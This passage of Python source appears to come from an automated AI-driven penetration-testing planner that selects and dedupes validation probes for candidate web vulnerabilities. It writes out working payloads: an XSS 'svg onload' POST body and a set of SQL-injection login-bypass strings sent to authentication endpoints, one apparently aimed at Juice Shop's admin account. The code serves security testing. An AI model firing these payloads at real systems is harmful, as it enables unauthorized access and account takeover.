            "<html" in low or "<!doctype" in low or "<body" in low)
        if ok:
            facts.append(
                f"server-side fetch indicated at {path}?{param}: internal "
                "retrieval of mission-root content (ssrf indication)")
    return facts


def _payload_probe_step(state: MissionState, pf: PotentialFinding,
                        url: str) -> Optional[Tuple[str, str]]:
    """Stage-2 dispatch: after plain/neutral probes are consumed, produce
    ONE class-specific percent-encoded payload probe per category."""
    base = url.split("?")[0]
    param = ""
    if "?" in url:
        from urllib.parse import urlsplit, parse_qs
        q = urlsplit(url).query
        names = list(parse_qs(q, keep_blank_values=True).keys()) if q else []
        param = names[0] if names else ""
    if not param:
        param = _known_query_param(state, pf)
    if not param:
        param = "comment" if "feedback" in base.lower() else "q"
    used = _used_probes(state)
    from app.nexus.validation_control import canonical_target as _canon
    canon_base = _canon(base)

    def _emit(probe_url: str) -> Optional[Tuple[str, str]]:
        canon_p = _canon(probe_url)
        if ("local_http_fetch", canon_p) in used or \
                ("local_http_fetch", canon_p, "POST") in used:
            return None
        return "local_http_fetch", f"local_http_fetch {probe_url}"

    if pf.category == "xss":
        get_p = _emit(xss_probe_url(base, param))
        if get_p is not None:
            return get_p
        # If GET probe already attempted or API endpoint, try POST probe
        if "/api/" in base.lower() or "feedback" in base.lower() or "comment" in base.lower():
            post_data = ('{"%s":"<svg/onload=alert(%s)>","rating":5}' % (param, XSS_CANARY)
                         if "feedback" in base.lower() else
                         '{"%s":"<svg/onload=alert(%s)>"}' % (param, XSS_CANARY))
            if ("local_http_fetch", canon_base, "POST") not in used:
                return "local_http_fetch", f"local_http_fetch -m POST --data {shlex.quote(post_data)} {base}"
        return None
    if pf.category == "sql_injection":
        from app.nexus.validation_controller import get_deterministic_sqli_probes
        for probe_url in get_deterministic_sqli_probes(base, param):
            p_step = _emit(probe_url)
            if p_step is not None:
                return p_step
        return None
    if pf.category == "ssrf":
        return _emit(ssrf_self_probe_url(base, param,
                                         state.target or ""))
    return None


def _used_probes(state: MissionState) -> set:
    """(tool, url) pairs already attempted by this mission.

    ``local_http_fetch`` may be used once per URL (a GET fetch and a POST
    validation count as different probes of the same URL). Successful probes
    are tracked in ``state.probed_urls``; denied/refused attempts live in
    ``failed_commands``. Phase 7 fix: URLs are compared CANONICALLY so
    trailing-slash/spelling variants cannot bypass the probe registry.
    """
    from app.nexus.validation_control import canonical_target as _canon
    used = set()
    for c in state.failed_commands:
        if not c:
            continue
        try:
            parts = shlex.split(c)
        except Exception:
            parts = c.split()
        tool = parts[0] if parts else ""
        url = (parts[-1] if parts else "")
        if tool != "local_http_fetch":
            continue
        if "-m POST" in c or "--method POST" in c:
            used.add((tool, _canon(url), "POST"))
        else:
            used.add((tool, _canon(url)))
    for entry in getattr(state, "probed_urls", None) or []:
        if entry.startswith("POST:"):
            used.add(("local_http_fetch", _canon(entry[5:]), "POST"))
        else:
            used.add(("local_http_fetch", _canon(entry)))
    for s in getattr(state, "steps", []) or []:
        c = getattr(s, "command", "") or ""
        tool = getattr(s, "tool", "") or ""
        if tool == "local_http_fetch" and c:
            try:
                parts = shlex.split(c)
            except Exception:
                parts = c.split()
            url = parts[-1] if parts else ""
            if "-m POST" in c or "--method POST" in c:
                used.add((tool, _canon(url), "POST"))
            else:
                used.add((tool, _canon(url)))
    for o in getattr(state, "execution_outcomes", None) or []:
        c = o.get("command", "") if isinstance(o, dict) else getattr(o, "command", "")
        tool = o.get("tool", "") if isinstance(o, dict) else getattr(o, "tool", "")
        if (tool == "local_http_fetch" or (c and c.startswith("local_http_fetch"))) and c:
            try:
                parts = shlex.split(c)
            except Exception:
                parts = c.split()
            url = parts[-1] if parts else ""
            if "-m POST" in c or "--method POST" in c:
                used.add(("local_http_fetch", _canon(url), "POST"))
            else:
                used.add(("local_http_fetch", _canon(url)))
    return used


_DOC_EXTS = (
    ".html", ".htm", ".md", ".txt", ".pdf", ".rst", ".doc", ".docx",
    ".xml", ".json", ".yaml", ".yml", ".css", ".js", ".map"
)

def _auth_path(url: str) -> bool:
    """A URL is an authentication path ONLY when its final segments perform an
    authentication ACTION (login/signin/register/password/...) or the surface
    classifier identifies it as auth (excluding static documents, cheatsheets,
    and generic profile/user pages).
    """
    path = url.split("://", 1)[-1]
    path = path.split("/", 1)[1] if "/" in path else ""
    low = path.lower().rstrip("/").split("?")[0]
    # Static documents and cheatsheets are NEVER JSON login endpoints
    if low.endswith(_DOC_EXTS) or "cheatsheet" in low or "documentation" in low or "guide" in low:
        return False
    segments = [seg for seg in low.split("/") if seg]
    from app.nexus.surface_tracker import _AUTH_ACTION_SEGMENTS
    if any(seg in _AUTH_ACTION_SEGMENTS for seg in segments):
        return True
    from app.nexus.surface_tracker import classify_surface
    cls, _ = classify_surface(path)
    if cls != "auth":
        return False
    if segments and segments[-1] in ("profile", "account", "user", "users", "my-account", "settings"):
        return False
    return True



def is_authentication_candidate(pf: "PotentialFinding") -> bool:
    """Phase 7 hard invariant (area 5): only candidates whose CATEGORY is an
    authentication hypothesis AND whose target classifies as an auth path
    may receive credential-injection probes. Never an admin configuration,
    version, or generic API endpoint 'because the model prioritized it'."""
    if (pf.category or "") not in ("web_authentication", "sql_injection"):
        return False
    return _auth_path(pf.target or "")


def ensure_auth_probe_target(url: str) -> bool:
    """Gate for generating/executing ANY credential-injection POST.

    True only when ``url`` is an authentication-classified path. A probe
    whose payload is a login-bypass attempt must never be pointed at an
    unrelated endpoint; callers either skip generation (validation chain)
    or refuse to treat the result as bypass evidence (planner)."""
    return _auth_path(url)


def _final_validation_ok(state: MissionState) -> bool:
    """A last-resort validation step may dip into the reporting reserve, as
    long as at least ``_FINAL_VALIDATION_FLOOR`` seconds remain (the report
    itself is generated instantly). This only ever relaxes the budget for a
    single gated validation step — never for scanners."""
    return remaining_mission_time(state) >= _FINAL_VALIDATION_FLOOR


_FINAL_VALIDATION_FLOOR = 5.0


def pending_validation_candidates(state: MissionState,
                                  threshold: Optional[float] = None) -> List[PotentialFinding]:
    """Unvalidated potential findings at/above the confidence threshold.

    Used to prevent reflection-based early completion: a mission may only
    stop early once the vulnerability is CONFIRMED (or once every candidate's
    approved validation capabilities have been exhausted).
    """
    if confirmed_vulnerability(state) is not None:
        from app.nexus.planner import is_full_pentest_mission, pentest_target_findings_met
        if not (is_full_pentest_mission(state) and not pentest_target_findings_met(state)):
            return []
    threshold = VALIDATION_CONFIDENCE_THRESHOLD if threshold is None else threshold
    # P8: abandoned candidates never re-enter validation; escalated candidates
    # leave the deterministic chain so the EXPLOITATION phase (reflection-
    # driven) can take over. Ordering is time-aware: candidates that already
    # consumed mission time lose priority to untouched candidates.
    from app.nexus.validation_control import (
        candidate_abandoned,
        candidate_escalated,
        effective_confidence,
    )
    rank = {"high": 0, "medium": 1, "low": 2}
    # P9: surface-aware ordering — a candidate's surface (untested
    # high-value vs previously tested) contributes to its rank, so an
    # unexplored high-value surface outranks a stale low-confidence
    # candidate (the planner rule) while tested surfaces are penalized.
    from app.nexus.surface_tracker import candidate_surface_bonus
    from app.nexus.ctf_objective import objective_bonus_active
    # P13/Phase 6: attack-chain bonus — candidates advancing a live chain
    # rank ahead of isolated candidates (bounded, ordering-only; never
    # touches confidence or the gate).
    from app.nexus.attack_chain import chain_bonus_for_candidate
    _obj_active = getattr(state, "ctf_objective", None) is not None and objective_bonus_active(state)
    # P18 (H2): evidence-gated eligibility — a candidate at 0.4–0.49 that
    # sits on a LIVE attack chain (READY/IN_PROGRESS) has structural evidence
    # behind it and enters the queue instead of dying silently below the
    # threshold. Plain sub-threshold candidates without chain backing stay
    # out (no junk validation).
    def _chain_backed(c: PotentialFinding) -> bool:
        if c.confidence < 0.4:
            return False
        key = f"candidate:{c.category}|{c.target or ''}"
        for _ch in getattr(state, "attack_chains", None) or []:
            # Accept both Pydantic model and dict shapes.
            _ch_status = (
                getattr(_ch, "status", None)
                if hasattr(_ch, "status")
                else _ch.get("status") if isinstance(_ch, dict) else None
            )
            _ch_node_ids = (
                getattr(_ch, "node_ids", None)
                if hasattr(_ch, "node_ids")
                else _ch.get("node_ids") if isinstance(_ch, dict) else None
            )
            if _ch_status in ("READY", "IN_PROGRESS") and key in (_ch_node_ids or []):
                return True
        return False

    # P42 F-20: telemetry for chain-backed candidates that enter
    # the validation queue.
    chain_backed_queued: List[Any] = []
    _chain_event_log = getattr(state, "validation_events", None)
    _can_log = isinstance(_chain_event_log, list)

    def _val_state_priority(c: PotentialFinding) -> int:
        st = getattr(c, "validation_state", "")
        if st == "VALIDATION_READY":
            return -1
        if st in ("BLOCKED", "REFUTED"):
            return 2
        return 0

    from app.nexus.validation_control import is_candidate_skipped_by_memory
    pending = sorted(
        (pf for pf in state.potential_findings
         if (pf.confidence >= threshold or _chain_backed(pf))
         and not candidate_abandoned(state, pf)
         and not candidate_escalated(state, pf)
         and not is_candidate_skipped_by_memory(state, pf)[0]
         and getattr(pf, "validation_state", "") not in ("CONFIRMED", "REFUTED")),
        key=lambda c: (_val_state_priority(c),
                       rank.get(c.priority, 3),
                       -(effective_confidence(state, c)
                         + candidate_surface_bonus(state, c.target)
                         + (_objective_rank_bonus(c) if _obj_active else 0.0)
                         + chain_bonus_for_candidate(state, c)
                         + _coverage_gain_bonus(state, c)),
                       c.target),
    )
    for _pf in pending:
        if _chain_backed(_pf):
            chain_backed_queued.append({
                "event": "chain_backed_queued",
                "candidate_id": getattr(_pf, "id", ""),
                "category": getattr(_pf, "category", ""),
                "target": getattr(_pf, "target", ""),
                "confidence": float(getattr(_pf, "confidence", 0.0) or 0.0),
            })
    if _can_log and chain_backed_queued:
        from app.core.config import CHAIN_EVENTS_CAP
        for ev in chain_backed_queued:
            if len(_chain_event_log) >= int(CHAIN_EVENTS_CAP):
                break
            _chain_event_log.append(ev)
    return pending


def _coverage_gain_bonus(state: MissionState, pf: PotentialFinding) -> float:
    """Calculate ranking bonus for candidates that expand vulnerability coverage."""
    bonus = 0.0
    sec_mem = getattr(state, "security_memory", None)
    if not sec_mem or not isinstance(sec_mem, dict):
        return 0.0

    target = pf.target or ""
    from app.services.security_memory import normalize_endpoint_path
    ep = normalize_endpoint_path(target)
    cat = (pf.category or "").lower().strip()

    # 1. Novelty bonus: Untested vulnerability class for this target
    untested_fams = sec_mem.get("untested_families") or []
    if cat in untested_fams:
        bonus += 0.35

    # 2. Uncovered endpoint bonus: Surface with no confirmed findings yet
    confirmed_findings = sec_mem.get("confirmed_findings") or []
    confirmed_endpoints = {cf.get("normalized_endpoint") for cf in confirmed_findings}
    if ep not in confirmed_endpoints:
        bonus += 0.25
    else:
        # Multi-vulnerability bonus on same endpoint:
        # If endpoint already has a confirmed finding of category A,
        # but candidate is testing category B on that endpoint!
        confirmed_cats_on_ep = {
            cf.get("category") for cf in confirmed_findings
            if cf.get("normalized_endpoint") == ep
        }
        if cat not in confirmed_cats_on_ep:
            bonus += 0.20

    return min(0.6, bonus)


def _objective_rank_bonus(pf: PotentialFinding) -> float:
    """Phase 4: bounded objective bonus for candidate ordering. Zero for
    generic missions (fields default to 0.0) — P8/P9 ordering unchanged."""
    gain = max(0.0, float(getattr(pf, "objective_gain", 0.0) or 0.0))
    rel = float(getattr(pf, "objective_relevance", 0.0) or 0.0)
    return round(min(0.6, gain + rel), 3)


def validation_tool_for(state: MissionState, pf: PotentialFinding) -> Optional[str]:
    """First gate-approved validation tool for ``pf`` not yet attempted.

    The tool is picked from the candidate's approved capability classes only;
    the AI never invents tool names and every step still passes the gate.
    """
    from app.nexus.capabilities import TOOL_CATEGORIES
    used = set(state.tool_attempts)
    used |= {shlex.split(c)[0] for c in state.failed_commands if c}
    for cap_cat in VALIDATION_TOOL_CATEGORIES.get(pf.category, ()):
        tools = _TOOL_ORDER.get(cap_cat) or [
            t for t, c in TOOL_CATEGORIES.items() if c == cap_cat
        ]
        for tool in tools:
            if tool not in used:
                return tool
    return None


def _alternate_object_url(state: MissionState,
                          pf: PotentialFinding) -> Optional[str]:
    """A same-endpoint, different-identifier URL for an object-access
    candidate, derived from its object_reference application fact
    (current_identifier + 1) or detected object path parameters. Target-scoped by
    construction: it is built from the candidate's own target host. Returns None
    when no object-reference fact is available or the identifier is not numeric."""
    af = getattr(state, "application_facts", None) or {}
    for rid in pf.evidence_refs:
        facts = af.get(rid) or {}
        for o in facts.get("object_refs") or []:
            try:
                cur = int(o.get("current_identifier", ""))
            except (TypeError, ValueError):
                continue
            host = (pf.target or "").split("://", 1)[-1].split("/", 1)[0]
            if not host:
                continue
            return (f"http://{host}/{o['path'].lstrip('/')}"
                    f"?{o['parameter']}={cur + 1}")

    # Support path-based IDOR (e.g. /rest/basket/1 -> /rest/basket/2)
    if getattr(pf, "target", ""):
        try:
            from app.nexus.idor_engine import extract_object_parameter_candidates, generate_alternate_ids, _build_url_with_id
            cands = extract_object_parameter_candidates(pf.target)
            if cands:
                cand = cands[0]
                alts = generate_alternate_ids(cand.original_value)
                if alts:
                    return _build_url_with_id(cand, pf.target, alts[0])
        except Exception:
            pass
    return None


def cheap_validation_probe(state: MissionState) -> Optional[MissionStep]:
    """A single cheap GET probe of the top potential finding's target.

    Used by the planner in HYPOTHESIS/VALIDATION before long-running scanner
    steps: fetching the candidate target directly (e.g. a login page) yields
    validation-relevant evidence for a few seconds instead of spending the
    mission on scanners. Fires for ANY potential finding (even below the
    confidence threshold — the probe is cheap evidence gathering, while the
    threshold still gates VALIDATION-phase escalation). Uses
    ``local_http_fetch`` only (the sandboxed loopback fetcher — curl/wget are
    SSRF-denied by the global policy), once per URL. Returns None when nothing
    is pending, the URL was already fetched, or the budget cannot fit.

    P47: when no application surface is yet known for the mission target's
    host, the FIRST call returns a generic web-discovery probe (``/``,
    ``/robots.txt``, ``/sitemap.xml``, ``/api``, ``/openapi.json``, etc.)
    instead of a candidate target probe. This is the same cheap-probe
    mechanism — only the URL is different, and the choice is target-
    agnostic (driven by the conventional metadata endpoints a generic
    HTTP application is likely to expose). Once the cheap discovery
    bootstrap has produced at least one application surface for the
    host, the original candidate-target behaviour resumes.
    """
    if confirmed_vulnerability(state) is not None:
        from app.nexus.planner import is_full_pentest_mission, pentest_target_findings_met
        if not (is_full_pentest_mission(state) and not pentest_target_findings_met(state)):
            return None

    # Prioritize eligible pending work items on secondary application ports (e.g. port 8820 /learn/login_form.php)
    try:
        from urllib.parse import urlsplit
        _tgt_raw = getattr(state, "target", "") or ""
        if "://" not in _tgt_raw:
            _tgt_raw = f"http://{_tgt_raw}"
        _tgt_port = urlsplit(_tgt_raw).port or (443 if urlsplit(_tgt_raw).scheme == "https" else 80)
        from app.nexus.work_item import get_eligible_work_items, work_item_to_step
        eligible = get_eligible_work_items(state)
        secondary_items = [
            it for it in eligible
            if int(it.get("port", _tgt_port)) != _tgt_port and it.get("application_path") not in ("/", "")
        ]
        if secondary_items:
            for best_item in secondary_items:
                step = work_item_to_step(state, best_item)
                if step is not None:
                    try:
                        from app.nexus.planner import is_step_skipped_by_memory
                        if is_step_skipped_by_memory(state, step)[0]:
                            best_item["status"] = "skipped"
                            continue
                    except Exception:
                        pass
                    ok, _ = tool_budget_check(state, step.tool)
                    if ok:
                        return step
    except Exception as ex:
        logger.debug(f"work item probe check failed: {ex}")

    # P47: generic web-discovery bootstrap — fires when no application
    # surface is yet known for the host. Wins over the candidate-target
    # probe path so the planner never burns the budget on heavy scanners
    # before it has at least one piece of application-level evidence.
    try:
        from app.nexus.web_discovery import (
            application_surface_known as _app_known,
            web_discovery_probe as _disc_probe,
        )
        from app.nexus.validation_control import canonical_target as _canon
        if not _app_known(state):
            _desc = _disc_probe(state)
            if _desc is not None:
                _url = _desc["url"]
                _canon_url = _canon(_url)
                _used = _used_probes(state)
                if (("local_http_fetch", _canon_url) not in _used
                        and ("local_http_fetch", _canon_url, "POST") not in _used):
                    _ok, _ = tool_budget_check(state, "local_http_fetch")
                    if _ok:
                        try:
                            from app.nexus.web_discovery import (
                                record_discovery_decision,
                            )
                            record_discovery_decision(
                                state, _url, _desc["path"], _desc["reason"])
                        except Exception:
                            pass
                        return MissionStep(
                            id=0,
                            description=("web-discovery: " + _desc["reason"]),
                            tool="local_http_fetch",
                            command=f"local_http_fetch {_url}",
                            status="pending",
                        )
    except Exception:
        pass
    # ── P9 planner rule (deterministic, generic) ──
    # "If a low-confidence candidate is consuming attention while a relevant
    # high-value surface remains unexplored, prefer the unexplored surface."
    # When an untested high-value surface exists and outranks the top pending
    # candidate's score, probe the surface first — a ~1-2s local_http_fetch
    # that may unlock the API/file surface before any scanner runs. Never
    # skips the gate: the probe is a normal MissionStep.
    from app.nexus.surface_tracker import (
        candidate_surface_bonus,
        untested_high_value_surfaces,
    )
    _surf = untested_high_value_surfaces(state)
    if _surf:
        # P8: no probes for candidates the validation control has abandoned.
        from app.nexus.validation_control import candidate_abandoned
        # ── Phase 3: StrategyEngine picks the probe target authoritatively.
        # The top ranked strategy's best untested high-value surface is
        # probed first; when the engine is silent (nothing grounded) the
        # existing P9 priority ordering applies unchanged.
        _best = _surf[0]
        try:
            from app.nexus.strategy_engine import top_strategies
            _strat = top_strategies(state)
            if _strat:
                _keys = set(_strat[0].target_surface_ids)
                _engine = next((s for s in _surf if s.get("key") in _keys), None)
                if _engine is not None:
                    _best = _engine
        except Exception:
            _best = _surf[0]
        _best_prio = float(_best.get("priority", 0.0))
        _top = next((c for c in (state.potential_findings or [])
                     if not candidate_abandoned(state, c)), None)
        _top_score = (0.0 if _top is None
                      else _top.confidence + candidate_surface_bonus(state, _top.target))
        if _best_prio > _top_score or not state.potential_findings:
            _host = _best.get("host", "") or state.target or "127.0.0.1"
            if _host.startswith(("http://", "https://")):
                _base = _host.rstrip("/")
            else:
                _base = f"http://{_host.rstrip('/')}"
            _path = _best.get("path", "") or "/"
            if _path.startswith("http://") or _path.startswith("https://"):
                _s_url = _path
            else:
                _s_url = f"{_base}/{_path.lstrip('/')}"
            _used = _used_probes(state)
            from app.nexus.validation_control import canonical_target as _canon
            _canon_s_url = _canon(_s_url)
            _is_auth = (_best.get("value_class") == "auth" or _auth_path(_s_url))
            if _is_auth:
                if ("local_http_fetch", _canon_s_url, "POST") not in _used:
                    _ok, _ = tool_budget_check(state, "local_http_fetch")
                    if _ok:
                        _payload = '{"email":"\' OR true--","password":"x"}'
                        return MissionStep(
                            id=0,
                            description=f"surface auth probe: {_path}",
                            tool="local_http_fetch",
                            command=f"local_http_fetch -m POST --data {shlex.quote(_payload)} {_s_url}",
                            status="pending",
                        )
            elif ("local_http_fetch", _canon_s_url) not in _used:
                _ok, _ = tool_budget_check(state, "local_http_fetch")
                if _ok:
                    return MissionStep(
                        id=0,
                        description=(f"surface probe: {_best.get('value_class', '')} "
                                     f"surface {_path}"),
                        tool="local_http_fetch",
                        command=f"local_http_fetch {_s_url}",
                        status="pending",
                    )
    used = _used_probes(state)
    from app.nexus.validation_control import candidate_abandoned, is_candidate_skipped_by_memory, canonical_target as _canon
    for pf in (state.potential_findings or []):
        if candidate_abandoned(state, pf) or is_candidate_skipped_by_memory(state, pf)[0]:
            continue
        url = _probe_url_for(pf, state)
        canon_url = _canon(url)
        is_auth = (pf.category in ("web_authentication", "sql_injection") and _auth_path(url))
        if is_auth:
            if ("local_http_fetch", canon_url, "POST") in used:
                continue
            ok, _ = tool_budget_check(state, "local_http_fetch")
            if not ok:
                continue
            _payload = '{"email":"\' OR true--","password":"x"}'
            return MissionStep(
                id=0,
                description=f"probe: {pf.category} on {pf.target}",
                tool="local_http_fetch",
                command=f"local_http_fetch -m POST --data {shlex.quote(_payload)} {url}",
                status="pending",
            )
        else:
            if ("local_http_fetch", canon_url) in used:
                continue
            ok, _ = tool_budget_check(state, "local_http_fetch")
            if not ok:
                continue
            return MissionStep(
                id=0,
                description=f"probe: {pf.category} on {pf.target}",
                tool="local_http_fetch",
                command=f"local_http_fetch {url}",
                status="pending",
            )
    return None


def next_validation_step(state: MissionState, pf: PotentialFinding) -> Optional[MissionStep]:
    """A gate-validated validation step for the top pending finding.

    For authentication/SQL-injection endpoints the planner generates a POST
    form-submission validation (read-only auth-bypass test) via
    ``local_http_fetch`` — the fastest deterministic way to exercise a login
    form. Other classes use their canonical invocation. The step still passes
    the full CommandProposal -> gate -> HITL -> executor chain. Returns None
    when nothing remains untried (allowing the planner to complete honestly).
    """
    from app.nexus.capabilities import TOOL_CATEGORIES
    from app.nexus.validation_control import candidate_key_of, tracker_for
    from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
    if is_benchmark_mode(state):
        if is_benchmark_metadata_endpoint(getattr(pf, "target", "") or ""):
            return None
        _probe_url = _probe_url_for(pf, state)
        if is_benchmark_metadata_endpoint(_probe_url):
            return None
    # P8: bounded validation — no candidate may receive more deterministic
    # validation attempts than the per-candidate budget.
    from app.nexus.validation_control import is_candidate_skipped_by_memory
    if is_candidate_skipped_by_memory(state, pf)[0]:
        return None
    t = tracker_for(state, candidate_key_of(pf))
    if int(t.get("attempts", 0)) >= _config.VALIDATION_MAX_ATTEMPTS_PER_CANDIDATE:
        return None

    # Autonomous Hardening: validation readiness check
    from app.nexus.validation_controller import evaluate_candidate_readiness, STATE_BLOCKED
    readiness, reason = evaluate_candidate_readiness(state, pf)
    if readiness == STATE_BLOCKED:
        if "authentication" in reason.lower():
            # Context missing: schedule acquisition probe before attempting validation
            _host = _asset_hostport(state.target or "", "127.0.0.1:3000")
            # Dynamically discover auth surface — works on any target
            _AUTH_PATH_CANDIDATES = [
                "/rest/user/login", "/api/login", "/auth/login", "/login",
                "/signin", "/sign-in", "/user/login", "/account/login",
                "/wp-login.php", "/admin/login", "/session", "/token",
            ]
            _login_url = None
            for _surf_val in (getattr(state, 'surfaces', None) or {}).values():
                _sp = _surf_val.get('path', '') or ''
                _vc = _surf_val.get('value_class', '') or ''
                if _vc == 'auth' or any(_sp == p or _sp.endswith(p) for p in _AUTH_PATH_CANDIDATES):
                    _sh = _surf_val.get('host') or _host
                    _login_url = f'http://{_sh}{_sp}'
                    break
            if _login_url is None:
                _login_url = f"http://{_host}/rest/user/login"
            if ("local_http_fetch", _login_url, "POST") not in _used_probes(state):
                _auth_payload = '{"email":"\' OR true--","password":"x"}'
                return MissionStep(
                    id=0,
                    description="acquire auth context for validation",
                    tool="local_http_fetch",
                    command=f"local_http_fetch -m POST --data {shlex.quote(_auth_payload)} {_login_url}",
                    status="pending",
                )
        return None

    url = _probe_url_for(pf, state)
    from app.nexus.surface_tracker import is_doc_path
    from app.nexus.work_item import is_path_exhausted
    if is_doc_path(url) or is_path_exhausted(state, url):
        return None
    used = _used_probes(state)
    tool = None
    command = ""

    # ── P6b: object-access validation — fetch the SAME object path with an
    # ALTERNATE identifier (deterministic, target-scoped, local_http_fetch
    # only). This is the minimal structural validation for an authorization
    # hypothesis: same endpoint, different object id.
    if pf.category == "web_authorization":
        alt_url = _alternate_object_url(state, pf)
        from app.nexus.validation_control import canonical_target as _canon
        canon_alt = _canon(alt_url) if alt_url else ""
        if (alt_url and ("local_http_fetch", canon_alt) not in used
                and ("local_http_fetch", canon_alt, "POST") not in used):
            tool = "local_http_fetch"
            command = f"local_http_fetch {alt_url}"

    if pf.category == "ssrf":
        _pp = _payload_probe_step(state, pf, url)
        if _pp is not None:
            tool, command = _pp

    if tool is None and "http_request" in VALIDATION_TOOL_CATEGORIES.get(pf.category, ()):
        # ── Phase 7 hard invariant (area 5): credential-injection probes
        # target ONLY authentication candidates on authentication-classified
        # paths. Benchmark evidence: ``_auth_path`` treated bare "admin" as
        # authentication, redirecting the "' OR true--" bypass payload to
        # /rest/admin/application-configuration (a config API). Both the
        # candidate category and the canonical target path must agree.
        if (pf.category in ("web_authentication", "sql_injection")
                and _auth_path(url)):
            # ── P18 (C1): credential-injection payload set ──
            # The single legacy payload ("username=' OR '1'='1") fails on
            # single-quote/email-field JSON login endpoints (live: 401) while
            # comment-terminated variants succeed (live: 200 + admin JWT).
            # Variants are tried in deterministic order; each attempted one is
            # recorded in failed_commands when it does not confirm, so the
            # next validation attempt tries the NEXT variant — no repeats.
            # (Inner double quotes are backslash-escaped so shlex parsing in
            # the proposal path recovers the exact JSON body.)
            _executed_cmds = {s.command.strip() for s in getattr(state, "steps", []) if getattr(s, "command", "")}
            for o in getattr(state, "execution_outcomes", []) or []:
                c = o.get("command", "") if isinstance(o, dict) else getattr(o, "command", "")
                if c:
                    _executed_cmds.add(c.strip())
            _failed_set = set(state.failed_commands) | _executed_cmds

            # ── Differential baseline check ──
            # verify_auth_bypass_behavior requires an authentic unsuccessful baseline
            # (HTTP 401/403) on the matching endpoint to prove authentication enforcement
            # before confirming a bypass. If no baseline rejection exists yet in state.steps,
            # schedule the baseline probe first.
            _has_baseline = False
            _norm_u = _normalize_target_url(url)
            for s in getattr(state, "steps", []) or []:
                s_cmd = getattr(s, "command", "") or ""
                s_raw_tgt = getattr(s, "target", "") or getattr(s, "target_asset", "") or ""
                if not s_raw_tgt and s_cmd:
                    _m_url = re.search(r"https?://[^\s'\"]+", s_cmd)
                    if _m_url:
                        s_raw_tgt = _m_url.group(0)
                s_tgt = _normalize_target_url(s_raw_tgt)
                if s_tgt != _norm_u:
                    continue
                s_oc = getattr(s, "outcome", None)
                st = None
                if isinstance(s_oc, dict):
                    st = s_oc.get("http_status") or s_oc.get("status_code")
                    if st is None:
                        _ec = s_oc.get("exit_code")
                        if isinstance(_ec, int) and 100 <= _ec <= 599:
                            st = _ec
                elif s_oc is not None:
                    st = getattr(s_oc, "http_status", None) or getattr(s_oc, "status_code", None)
                if st is None:
                    s_out = getattr(s, "output", "") or ""
                    m_st = re.search(r"\bHTTP(?:/\d\.\d)?\s+(\d{3})\b", s_out[:400])
                    if m_st:
                        st = int(m_st.group(1))
                if st is None:
                    s_err = getattr(s, "stderr", "") or (s_oc.get("stderr", "") if isinstance(s_oc, dict) else "")
                    m_err_st = re.search(r"\bHTTP(?:/\d\.\d)?\s+(\d{3})\b", s_err)
                    if m_err_st:
                        st = int(m_err_st.group(1))
                if st in (401, 403):
                    _has_baseline = True
                    break

            # Generic baseline payload — target-agnostic
            _baseline_payload = '{"email":"invalid_user@pentest.internal","password":"wrong_pass__baseline"}'
            _base_alt1 = f"local_http_fetch -m POST --data {shlex.quote(_baseline_payload)} {url}"
            _base_alt2 = 'local_http_fetch -m POST --data "%s" %s' % (_baseline_payload.replace('"', '\\"'), url)
            _base_alt3 = f'local_http_fetch -m POST --data "{_baseline_payload}" {url}'

            # Generic auth bypass payloads — email/username/form-urlencoded
            _AUTH_BYPASS_VARIANTS = (
                "{\"email\":\"' OR true--\",\"password\":\"x\"}",
                "{\"email\":\"admin@juice-sh.op'--\",\"password\":\"x\"}",
                "{\"email\":\"admin'--\",\"password\":\"x\"}",
                "{\"username\":\"admin'--\",\"password\":\"x\"}",
                "{\"username\":\"' OR 1=1--\",\"password\":\"x\"}",
                "username=admin%27--&password=x",
                "email=admin%40test.internal%27--&password=x",
                "username=' OR '1'='1",
                "user=' OR 1=1--&pass=x",
            )
            _remaining_bypass = [
                _p for _p in _AUTH_BYPASS_VARIANTS
                if not any(
                    c in _failed_set for c in (
                        f"local_http_fetch -m POST --data {shlex.quote(_p)} {url}",
                        'local_http_fetch -m POST --data "%s" %s' % (_p.replace('"', '\\"'), url),
                        f'local_http_fetch -m POST --data "{_p}" {url}',
                    )
                )
            ]
            if not _remaining_bypass:
                pass
            elif not _has_baseline and not any(c in _executed_cmds for c in (_base_alt1, _base_alt2, _base_alt3)):
                tool = "local_http_fetch"
                command = _base_alt1
            else:
                for _payload in _remaining_bypass:
                    _alt1 = f"local_http_fetch -m POST --data {shlex.quote(_payload)} {url}"
                    tool = "local_http_fetch"
                    command = _alt1
                    break
        elif pf.category in ("sql_injection", "xss", "ssrf") and not _auth_path(url):
            # Autonomous Hardening: injection candidates validate immediately via payload probes
            _pp = _payload_probe_step(state, pf, url)
            if _pp is not None:
                tool, command = _pp
        elif ("local_http_fetch", url) not in used and ("local_http_fetch", url, "POST") not in used:
            tool = "local_http_fetch"
            command = f"local_http_fetch {url}"

    if tool is None and pf.category in ("sql_injection", "xss", "ssrf") and not _auth_path(url):
        _pp = _payload_probe_step(state, pf, url)
        if _pp is not None:
            tool, command = _pp

    if tool is None and pf.category != "ssrf" and ("local_http_fetch", url) not in used and ("local_http_fetch", url, "POST") not in used:
        tool = "local_http_fetch"
        command = f"local_http_fetch {url}"

    if tool is None and pf.category != "ssrf" and not _auth_path(url):
        # ── P14: parameter-aware probe — when the plain URL was already
        # fetched, ONE neutral deterministic probe exercising a KNOWN query
        # parameter (from structured application facts or the target's own
        # query string) observes parameterized behavior. Never an attack
        # payload; deduped through the same probe registry.
        param = _known_query_param(state, pf)
        if param:
            probe_url = f"{url.split('?')[0]}?{param}=a"
            if ("local_http_fetch", probe_url) not in used \
                    and ("local_http_fetch", probe_url, "POST") not in used:
                tool = "local_http_fetch"
                command = f"local_http_fetch {probe_url}"

    if tool is None:
        # P8: bounded validation — the semantic strategy budget is enforced
        # here so name-variant tools (ffuf/dirsearch/gobuster/... are all
        # "directory enumeration") can never re-run the same action for the
        # same candidate. When the budget is exhausted the chain ends and the
        # candidate is abandoned or escalated by validation_control (evidence
        # already recorded).
        # P47: heavy-scanner gate. When no application surface is yet known
        # for the candidate's host, refuse the heavy-scanner fallback
        # (sqlmap / nuclei / nikto / ffuf). The deterministic chain ends so
        # reflection resumes; the next iteration's ``cheap_validation_probe``
        # picks the next generic web-discovery URL (via ``web_discovery``),
        # so the discovery bootstrap can produce application evidence BEFORE
        # any scanner is allowed. This is the structural fix for the P43
        # failure: 4-curl initial plan was approved but the validation chain
        # reached for sqlmap/nuclei/nikto before any HTTP discovery ran.
        from app.nexus.web_discovery import application_surface_known
        try:
            from urllib.parse import urlsplit as _us
            _pf_host = (getattr(pf, "target", "") or "").split(
